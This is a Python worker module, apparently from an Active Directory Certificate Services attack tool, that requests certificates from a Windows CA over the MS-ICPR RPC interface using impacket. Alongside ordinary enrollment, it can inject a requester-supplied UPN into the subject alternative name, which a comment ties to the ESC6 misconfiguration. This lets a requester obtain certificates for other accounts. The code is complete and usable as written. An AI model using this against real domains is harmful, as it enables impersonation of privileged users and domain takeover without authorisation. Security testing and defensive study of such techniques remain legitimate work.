"""Isolated MS-ICPR enrollment worker: JSON payload on stdin, JSON outcome on stdout."""
from __future__ import annotations

import json
import logging
import sys
from contextlib import suppress
from typing import Any

from impacket.dcerpc.v5 import icpr

from ce2t.models.certificate import Disposition
from ce2t.transport.rpc_worker import error_text, smb_rpc

CERT_PIPE = r"\cert"
# certsrv CR_DISP_* request dispositions.
DISPOSITIONS = {
    2: Disposition.DENIED,
    3: Disposition.ISSUED,
    5: Disposition.PENDING,
}


def request_certificate(payload: dict[str, Any]) -> dict[str, Any]:
    dce = None
    try:
        _, dce = smb_rpc(payload, CERT_PIPE)
        dce.connect()
        dce.bind(icpr.MSRPC_UUID_ICPR)
        attributes = [f"CertificateTemplate:{payload['template']}"]
        if payload.get("upn"):
            # san: is honoured only by a CA that accepts requester-supplied names (ESC6).
            attributes.append(f"san:upn={payload['upn']}")
        request = icpr.CertServerRequest()
        request["dwFlags"] = 0
        request["pwszAuthority"] = icpr.checkNullString(payload["ca_name"])
        request["pdwRequestId"] = 0
        request["pctbAttribs"] = _blob(
            icpr.checkNullString("\n".join(attributes)).encode("utf-16le")
        )
        request["pctbRequest"] = _blob(bytes.fromhex(payload["csr"]))
        response = dce.request(request)
        certificate = b"".join(response["pctbEncodedCert"]["pb"])
        return {
            "disposition": DISPOSITIONS.get(
                int(response["pdwDisposition"]), Disposition.FAILED
            ).value,
            "request_id": int(response["pdwRequestId"]),
            "message": _text(response["pctbDispositionMessage"]),
            "certificate": certificate.hex() if certificate else None,
            "errors": [],
        }
    except Exception as exc:
        return {
            "disposition": Disposition.FAILED.value,
            "request_id": 0,
            "message": "",
            "certificate": None,
            "errors": [error_text("Certificate enrollment", exc)],
        }
    finally:
        if dce is not None:
            with suppress(Exception):
                dce.disconnect()


def _blob(data: bytes) -> Any:
    blob = icpr.CERTTRANSBLOB()
    blob["cb"] = len(data)
    blob["pb"] = data
    return blob


def _text(blob: Any) -> str:
    try:
        return b"".join(blob["pb"]).decode("utf-16le").rstrip("\x00")
    except (UnicodeDecodeError, TypeError, KeyError):
        return ""


if __name__ == "__main__":
    logging.disable(logging.CRITICAL)
    try:
        print(json.dumps(request_certificate(json.load(sys.stdin))))
    except Exception:
        print(
            json.dumps(
                {
                    "disposition": Disposition.FAILED.value,
                    "request_id": 0,
                    "message": "",
                    "certificate": None,
                    "errors": ["Certificate enrollment worker failed"],
                }
            )
        )
